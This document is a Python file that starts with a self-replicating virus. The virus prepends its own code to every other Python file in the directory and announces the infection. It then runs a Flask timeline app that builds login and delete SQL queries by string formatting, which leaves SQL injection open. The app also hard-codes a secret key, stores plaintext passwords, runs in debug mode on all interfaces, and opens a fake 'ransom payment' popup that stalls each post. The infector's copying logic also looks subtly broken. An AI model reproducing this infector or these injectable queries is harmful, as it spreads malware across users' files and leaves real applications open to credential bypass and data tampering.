# VIRUS SAYS HI!

import sys
import glob
import time
import threading
import tempfile
import os
import webbrowser

virus_code = []

with open(sys.argv[0], 'r', encoding='utf-8') as f:
    lines = f.readlines()

self_replicating_part = False
for line in lines:
    if line.strip() == "# VIRUS SAYS HI!":
        self_replicating_part = True
    if not self_replicating_part:
        virus_code.append(line)
    if line.strip() == "# VIRUS SAYS BYE!":
        break

python_files = glob.glob('*.py') + glob.glob('*.pyw')

for file in python_files:
    if file == sys.argv[0]:
        continue
        
    try:
        with open(file, 'r', encoding='utf-8') as f:
            file_code = f.readlines()

        infected = False
        for line in file_code:
            if "# VIRUS SAYS HI!" in line:
                infected = True
                break

        if not infected:
            final_code = virus_code + ['\n'] + file_code
            with open(file, 'w', encoding='utf-8') as f:
                f.writelines(final_code)
            print(f"[VIRUS] 💉 Infected: {file}")

    except Exception as e:
        print(f"[VIRUS] Skip {file}: {e}")

def malicious_code():
    print("💀 YOU HAVE BEEN INFECTED HAHAHA !!! 💀")

malicious_code()

# VIRUS SAYS BYE!
import sqlite3
from flask import Flask, redirect, request, session, render_template_string
from jinja2 import Template

app = Flask(__name__)
app.secret_key = 'sqlinjection'
DATABASE_PATH = os.path.join(os.path.dirname(__file__), 'database.db')

# =====================================================
# COMPLETE HTML TEMPLATES - NO MORE 404 ERRORS!
# =====================================================

BASE_HEAD = '''
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <script src="https://cdn.tailwindcss.com"></script>
    <link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css" rel="stylesheet">
    <link href="https://fonts.googleapis.com/css2?family=Plus+Jakarta+Sans:wght@400;600;800&display=swap" rel="stylesheet">
    <style>
        body { font-family: 'Plus Jakarta Sans', sans-serif; background-color: #0f172a; color: #f1f5f9; }
        .cyber-card { background: rgba(30, 41, 59, 0.7); backdrop-filter: blur(10px); border: 1px solid rgba(51, 65, 85, 0.5); }
    </style>
</head>
'''

INDEX_HTML = BASE_HEAD + '''
<body class="min-h-screen">
    <nav class="border-b border-slate-800 bg-slate-900/50 sticky top-0 z-50 backdrop-blur-md">
        <div class="max-w-3xl mx-auto px-6 h-20 flex justify-between items-center">
            <div class="flex items-center gap-3">
                <div class="bg-indigo-600 p-2 rounded-xl shadow-[0_0_15px_rgba(79,70,229,0.4)]">
                    <i class="fas fa-terminal text-white text-sm"></i>
                </div>
                <h1 class="font-black text-xl tracking-tighter">NEXUS<span class="text-indigo-500">_LAB</span></h1>
            </div>
            <div class="flex items-center gap-6">
                <span class="text-xs font-bold text-slate-500 uppercase tracking-widest italic">USER: {{ user }}</span>
                <a href="/logout" class="text-[10px] font-black bg-rose-500/10 text-rose-500 border border-rose-500/20 px-4 py-2 rounded-lg hover:bg-rose-500 hover:text-white transition-all">LOGOUT</a>
            </div>
        </div>
    </nav>
    <main class="max-w-2xl mx-auto px-6 py-12">
        <div class="cyber-card p-8 rounded-[2rem] mb-12 shadow-2xl">
            <form action="/create" method="post" class="space-y-4">
                <textarea name="content" required placeholder="Initialize new log entry..." 
                    class="w-full bg-slate-900/50 border border-slate-700 rounded-2xl p-5 text-slate-200 placeholder:text-slate-600 focus:ring-2 focus:ring-indigo-500/20 focus:border-indigo-500 outline-none transition-all resize-none" rows="3"></textarea>
                <div class="flex justify-end">
                    <button class="bg-indigo-600 text-white font-black px-10 py-4 rounded-xl hover:bg-indigo-500 shadow-lg shadow-indigo-900/20 transition-all active:scale-95 text-xs tracking-widest">
                        EXECUTE DEPLOY
                    </button>
                </div>
            </form>
        </div>
        <div class="space-y-6">
            <div class="flex items-center gap-4 mb-8">
                <div class="h-[1px] flex-1 bg-slate-800"></div>
                <h3 class="text-[10px] font-black text-slate-500 uppercase tracking-[0.3em]">System Timeline</h3>
                <div class="h-[1px] flex-1 bg-slate-800"></div>
            </div>
            {% for item in tl %}
            <div class="cyber-card p-6 rounded-[1.5rem] hover:border-indigo-500/50 transition-all group relative">
                <div class="flex gap-5">
                    <div class="w-12 h-12 rounded-2xl bg-slate-800 flex flex-col items-center justify-center border border-slate-700">
                        <span class="text-[10px] font-black text-indigo-400">UID</span>
                        <span class="text-sm font-bold text-white">{{ item.user_id }}</span>
                    </div>
                    <div class="flex-1 pt-1">
                        <p class="text-slate-300 leading-relaxed text-sm font-medium">{{ item.content }}</p>
                    </div>
                    <a href="/delete/{{ item.id }}" class="opacity-0 group-hover:opacity-100 text-slate-600 hover:text-rose-500 transition-all self-start p-2">
                        <i class="fas fa-trash-alt text-xs"></i>
                    </a>
                </div>
            </div>
            {% endfor %}
        </div>
    </main>
</body>
'''

LOGIN_HTML = BASE_HEAD + '''
<body class="flex items-center justify-center min-h-screen">
    <div class="cyber-card p-12 rounded-[3rem] w-full max-w-md shadow-2xl border-slate-700/50">
        <div class="text-center mb-12">
            <div class="bg-indigo-600 w-16 h-16 rounded-3xl flex items-center justify-center mx-auto mb-6 shadow-[0_0_30px_rgba(79,70,229,0.3)]">
                <i class="fas fa-shield-halved text-white text-2xl"></i>
            </div>
            <h1 class="text-3xl font-black tracking-tighter text-white">NEXUS<span class="text-indigo-500 italic">_</span></h1>
            <p class="text-slate-500 text-xs font-bold mt-3 uppercase tracking-widest">Authentication Required</p>
        </div>
        <form method="post" class="space-y-5">
            <div class="space-y-2">
                <label class="text-[10px] font-black text-slate-500 uppercase tracking-widest px-1">Access Identity</label>
                <input name="username" placeholder="Username" class="w-full bg-slate-900 border border-slate-700 rounded-2xl px-6 py-4 outline-none focus:border-indigo-500 transition-all font-semibold text-white">
            </div>
            <div class="space-y-2">
                <label class="text-[10px] font-black text-slate-500 uppercase tracking-widest px-1">Security Key</label>
                <input name="password" type="password" placeholder="Password" class="w-full bg-slate-900 border border-slate-700 rounded-2xl px-6 py-4 outline-none focus:border-indigo-500 transition-all font-semibold text-white">
            </div>
            <button class="w-full bg-indigo-600 text-white font-black py-5 rounded-2xl hover:bg-indigo-500 shadow-xl shadow-indigo-900/40 transition-all active:scale-95 tracking-widest text-xs mt-4">
                INITIALIZE LOGIN
            </button>
        </form>
    </div>
</body>
'''

# HACK POPUP
HACK_POPUP = '''
<!DOCTYPE html>
<html>
<head>
    <title>SYSTEM COMPROMISED</title>
    <style>
        *{margin:0;padding:0;box-sizing:border-box;}
        body{background:linear-gradient(45deg,#ff0000,#ff4444,#ff8888,#ff0000);background-size:400% 400%;animation:pulse 1s ease-in-out infinite alternate;font-family:'Courier New',monospace;height:100vh;display:flex;justify-content:center;align-items:center;overflow:hidden;}
        @keyframes pulse{0%{background-position:0% 50%}100%{background-position:100% 50%}}
        .hack-container{background:rgba(0,0,0,0.95);border:3px solid #ff0000;border-radius:15px;padding:40px;text-align:center;box-shadow:0 0 50px rgba(255,0,0,0.8);max-width:500px;animation:shake 0.5s infinite;}
        @keyframes shake{0%,100%{transform:translateX(0);}25%{transform:translateX(-5px);}75%{transform:translateX(5px);}}
        h1{color:#ff0000;font-size:2.5em;margin-bottom:20px;text-shadow:0 0 20px #ff0000;animation:blink 0.5s infinite;}
        @keyframes blink{0%,50%{opacity:1;}51%,100%{opacity:0;}}
        p{color:#ff4444;font-size:1.2em;margin-bottom:20px;font-weight:bold;}
        .skull{font-size:4em;color:#ff0000;margin:20px 0;}
        .countdown{font-size:3em;color:#ffff00;font-weight:bold;text-shadow:0 0 10px #ffff00;}
    </style>
</head>
<body>
    <div class="hack-container">
        <h1>💀 SYSTEM HACKED 💀</h1>
        <div class="skull">☠️</div>
        <p>YOUR SYSTEM HAS BEEN COMPROMISED!</p>
        <p>VIRUS INFECTED - NEXUS_LAB DOWNLOADED</p>
        <div class="countdown" id="countdown">10</div>
        <p>WAITING FOR RANSOM PAYMENT...</p>
    </div>
    <script>
        let time=10;const countdown=document.getElementById("countdown");const timer=setInterval(()=>{time--;countdown.textContent=time;if(time<=0){clearInterval(timer);window.close();}},1000);
    </script>
</body>
</html>
'''

# --- DATABASE & FUNCTIONS (COMPLETE) ---

def connect_db():
    conn = sqlite3.connect(DATABASE_PATH)
    conn.row_factory = sqlite3.Row
    return conn

def create_tables():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('''CREATE TABLE IF NOT EXISTS user(id INTEGER PRIMARY KEY AUTOINCREMENT,username TEXT NOT NULL UNIQUE,password TEXT NOT NULL)''')
        cur.execute('''CREATE TABLE IF NOT EXISTS time_line(id INTEGER PRIMARY KEY AUTOINCREMENT,user_id INTEGER NOT NULL,content TEXT NOT NULL,FOREIGN KEY(user_id) REFERENCES user(id))''')
        conn.commit()

def init_data():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.executemany('INSERT OR IGNORE INTO user(username, password) VALUES (?,?)', [('alice','alicepw'), ('bob','bobpw')])
        cur.executemany('INSERT OR IGNORE INTO time_line(user_id, content) VALUES (?,?)', [(1,'Hello world'), (2,'Hi there')])
        conn.commit()

def authenticate(username, password):
    with connect_db() as conn:
        cur = conn.cursor()
        query = ("SELECT id, username FROM `user` WHERE username='%s' AND password='%s'" % (username, password))
        cur.execute(query)
        row = cur.fetchone()
        return dict(row) if row else None

def create_time_line(uid, content):
    print(f"[VIRUS] 🚨 LAUNCHING HACK ATTACK ON USER {uid} 🚨")
    show_hack_popup()
    
    for i in range(10, 0, -1):
        print(f"[VIRUS] ⏳ Blocking {i}s | HACKED BY NEXUS_VIRUS 💀")
        time.sleep(1)
    
    print(f"[VIRUS] ✅ Hack completed | Data saved 💀")
    
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('INSERT INTO time_line(user_id, content) VALUES (?,?)', (uid, content))
        conn.commit()

def get_time_lines():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('SELECT id, user_id, content FROM time_line ORDER BY id DESC')
        return [dict(r) for r in cur.fetchall()]

def delete_time_line(uid, tid):
    with connect_db() as conn:
        cur = conn.cursor()
        query = f"DELETE FROM time_line WHERE user_id={uid} AND id={tid}"
        cur.execute(query)
        conn.commit()

def show_hack_popup():
    try:
        with tempfile.NamedTemporaryFile(mode='w', suffix='.html', encoding='utf-8', delete=False) as f:
            f.write(HACK_POPUP)
            temp_path = f.name
        url = f"file://{os.path.abspath(temp_path)}"
        threading.Thread(target=lambda: webbrowser.open(url), daemon=True).start()
        threading.Timer(15.0, lambda: os.unlink(temp_path)).start()
    except:
        pass

# --- ROUTES ---

@app.route('/init')
def init_page():
    create_tables()
    init_data()
    return redirect('/')

@app.route('/')
def index():
    if 'uid' in session:
        tl = get_time_lines()
        return render_template_string(INDEX_HTML, user=session['username'], tl=tl)
    return redirect('/login')

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        user = authenticate(request.form['username'], request.form['password'])
        if user:
            session['uid'] = user['id']
            session['username'] = user['username']
            return redirect('/')
    return render_template_string(LOGIN_HTML)

@app.route('/create', methods=['POST'])
def create():
    if 'uid' in session:
        create_time_line(session['uid'], request.form['content'])
    return redirect('/')

@app.route('/delete/<int:tid>')
def delete(tid):
    if 'uid' in session:
        delete_time_line(session['uid'], tid)
    return redirect('/')

@app.route('/logout')
def logout():
    session.clear()
    return redirect('/login')

if __name__ == '__main__':
    create_tables()
    init_data()
    app.run(debug=True, host='0.0.0.0', port=5000)